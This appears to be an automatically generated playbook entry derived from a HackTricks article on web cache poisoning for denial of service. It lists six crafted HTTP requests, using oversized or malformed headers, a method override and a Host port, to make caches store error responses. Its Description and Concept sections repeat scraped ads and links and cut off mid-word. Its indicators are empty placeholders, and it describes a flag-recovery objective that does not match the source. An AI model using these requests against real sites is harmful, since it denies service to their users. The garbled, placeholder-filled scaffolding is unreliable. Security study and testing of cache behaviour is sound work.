# Cache Poisoning to DoS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A8CC05FD14F77C6`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/cache-deception/cache-poisoning-to-dos.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/cache-deception/cache-poisoning-to-dos.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

https://anasbetis023.medium.com/dont-trust-the-cache-exposing-web-cache-poisoning-and-deception-vulnerabilities-3a829f221f52 https://youst.in/posts/cache-poisoning-at-scale/?source=post\_page-----3a829f221f52-------------------------------- Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitti

## Concept

https://anasbetis023.medium.com/dont-trust-the-cache-exposing-web-cache-poisoning-and-deception-vulnerabilities-3a829f221f52 https://youst.in/posts/cache-poisoning-at-scale/?source=post\_page-----3a829f221f52-------------------------------- Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitti

## Objective

Reproduce the documented solution for Cache Poisoning to DoS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** GET / HTTP/1.1
Host: redacted.com
X-Oversize-Hedear:Big-Value-000000000000000

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** GET / HTTP/1.1
Host: redacted.com
X-Meta-Hedear:Bad Chars\n \r

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** GET /anas/repos HTTP/2
Host: redacted.com
Content-Type: HelloWorld

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
GET /app.js HTTP/2
Host: redacted.com
X-Amz-Website-Location-Redirect: someThing

HTTP/2 403 Forbidden
Cache: hit

Invalid Header

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** GET /blogs HTTP/1.1
Host: redacted.com
HTTP-Method-Override: POST

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** GET /index.html HTTP/1.1
Host: redacted.com:1

HTTP/1.1 301 Moved Permanently
Location: https://redacted.com:1/en/index.html
Cache: miss

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/cache-deception/cache-poisoning-to-dos.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/cache-deception/cache-poisoning-to-dos.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
